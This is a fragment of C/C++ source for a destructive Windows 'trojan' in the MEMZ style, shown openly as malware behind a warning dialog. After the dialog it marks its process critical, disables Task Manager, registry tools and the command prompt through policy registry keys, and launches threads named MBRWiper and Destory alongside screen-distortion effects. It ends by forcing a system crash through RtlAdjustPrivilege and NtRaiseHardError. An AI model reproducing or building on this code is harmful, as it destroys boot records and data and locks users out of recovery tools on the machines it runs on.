		if (MessageBoxW(NULL, L"**F̸I̷N̶A̸L̷ ̸W̶A̴R̶N̷I̴N̷G̴!̸** T̷h̵i̸s̶ ̸t̴r̷o̵j̴a̷n̵ ̶h̵a̷s̷ ̷a̶ ̷l̴o̸t̶ ̷o̵f̷ ̸d̵e̴s̸t̶r̴u̶c̷t̴i̸v̶e̷ ̷p̴o̸t̷e̶n̷t̸i̵a̶l̵. Y̴o̵u̶ ̸w̴i̶l̷l̴ ̸l̵o̶s̷e̶ ̴a̴l̶l̵ ̷o̸f̷ ̸y̵o̷u̵r̷ ̴d̵a̸t̷a̶ ̷i̶f̴ ̸y̷o̵u̸ ̶c̵o̶n̷t̷i̸n̵u̸e̸, ̸ ̸a̷n̴d̵ ̷t̶h̵e̶ ̴c̸r̴e̵a̶t̵o̷r̵ ̷w̵i̷l̶l̸ ̵n̷o̴t̵ ̴b̸e̶ ̴r̸e̴s̵p̴o̶n̸s̵i̴b̵l̸e̴ ̴f̷o̴r̵ ̵a̸n̴y̷ ̵o̸f̵ ̶t̴h̷e̵ ̵d̶a̸m̵a̶g̷e̵ ̸c̸a̵u̸s̴e̵d̶. T̷h̸i̵s̷ ̴i̵s̶ ̶n̸o̷t̷ ̵m̶e̷a̵n̶t̴ ̴t̷o̷ ̷b̷e̶ ̸m̴a̸l̴i̸c̷i̵o̶u̵s̸, ̷ ̴b̷u̷t̵ ̴s̵i̸m̷p̶l̸y̵ ̸f̷o̷r̵ ̶e̸n̶t̵e̵r̶t̴a̵i̴n̴m̶e̴n̷t̸ ̷a̸n̵d̶ ̸e̵d̸u̴c̵a̴t̸i̷o̴n̶a̴l̶ ̷p̵u̴r̸p̴o̸s̵e̷s̶. ☠̴ ̶A̶R̵E̴ ̴Y̷O̷U̸ ̶S̷U̵R̸E̵ ̸Y̷O̸U̶ ̴W̴A̵N̸T̶ ̷T̸O̴ ̸C̶O̴N̸T̷I̴N̴U̷E̸ ? ̷ * *T̴H̶I̵S̷ ̷I̴S̴ ̸Y̷O̴U̵R̴ ̴F̸I̷N̵A̵L̶ ̶C̴H̷A̴N̷C̸E̶.̴ * * S̵T̸O̷P̶ ̸T̷H̵I̷S̸ ̶P̵R̴O̶G̷R̵A̶M̴ ̶N̴O̸W̶.̵.̸.̴ ̷O̴R̶ ̷C̸O̶N̵T̸I̴N̸U̵E̸ ̶A̴T̷ ̴Y̸O̷U̸R̵ ̴O̷W̵N̴ ̶R̴I̸S̷K̸. ", L"Last Warning", MB_YESNO | MB_ICONEXCLAMATION) == IDNO)
		{
			ExitProcess(0);
		}
		else
		{
			ProcessIsCritical();
			reg_add(HKEY_CURRENT_USER, L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableTaskMgr", REG_DWORD, 1);
			reg_add(HKEY_CURRENT_USER, L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableRegistryTools", REG_DWORD, 1);
			reg_add(HKEY_CURRENT_USER, L"SOFTWARE\\Policies\\Microsoft\\Windows\\System", L"DisableCMD", REG_DWORD, 2);
			CreateThread(0, 0, notaskbar, 0, 0, 0);
			CreateThread(0, 0, Destory, 0, 0, 0);
			CreateThread(0, 0, TextProc, 0, 0, 0);
			CreateThread(0, 0, MBRWiper, 0, 0, 0);
			HANDLE thread1 = CreateThread(0, 0, shader1, 0, 0, 0);
			HANDLE thread1dot1 = CreateThread(0, 0, shader1dot1, 0, 0, 0);
			sound1();
			Sleep(20000);
			TerminateThread(thread1, 0);
			CloseHandle(thread1);
			InvalidateRect(0, 0, 0);
			TerminateThread(thread1dot1, 0);
			CloseHandle(thread1dot1);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			HANDLE thread2 = CreateThread(0, 0, melt, 0, 0, 0);
			sound2();
			Sleep(20000);
			TerminateThread(thread2, 0);
			CloseHandle(thread2);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			HANDLE thread33 = CreateThread(0, 0, memz, 0, 0, 0);
			sound3();
			Sleep(20000);
			TerminateThread(thread33, 0);
			CloseHandle(thread33);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			CreateThread(0, 0, Destory2, 0, 0, 0);
			HANDLE thread3 = CreateThread(0, 0, slidingscreen, 0, 0, 0);
			sound4();
			Sleep(20000);
			TerminateThread(thread3, 0);
			CloseHandle(thread3);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			HANDLE thread4 = CreateThread(0, 0, textout1, 0, 0, 0);
			HANDLE thread3dot1 = CreateThread(0, 0, slidingscreen2, 0, 0, 0);
			sound5();
			Sleep(20000);
			TerminateThread(thread3dot1, 0);
			CloseHandle(thread3dot1);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			HANDLE thread6 = CreateThread(0, 0, final, 0, 0, 0);
			sound6();
			Sleep(20000);
			TerminateThread(thread6, 0);
			CloseHandle(thread6);
			InvalidateRect(0, 0, 0);
			TerminateThread(thread4, 0);
			CloseHandle(thread4);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			HANDLE thread7 = CreateThread(0, 0, masher, 0, 0, 0);
			HANDLE thread7dot1 = CreateThread(0, 0, icons, 0, 0, 0);
			sound7();
			Sleep(20000);
			TerminateThread(thread7, 0);
			CloseHandle(thread7);
			InvalidateRect(0, 0, 0);
			TerminateThread(thread7dot1, 0);
			CloseHandle(thread7dot1);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			BOOLEAN bl;
			DWORD response;
			NRHEdef NtRaiseHardError = (NRHEdef)GetProcAddress(LoadLibraryW(L"ntdll"), "NtRaiseHardError");
			RAPdef RtlAdjustPrivilege = (RAPdef)GetProcAddress(LoadLibraryW(L"ntdll"), "RtlAdjustPrivilege");
			RtlAdjustPrivilege(19, 1, 0, &bl);
			NtRaiseHardError(0xDAAAAAAD, 0, 0, 0, 6, &response);
			Sleep(-1);
		}
	}
}
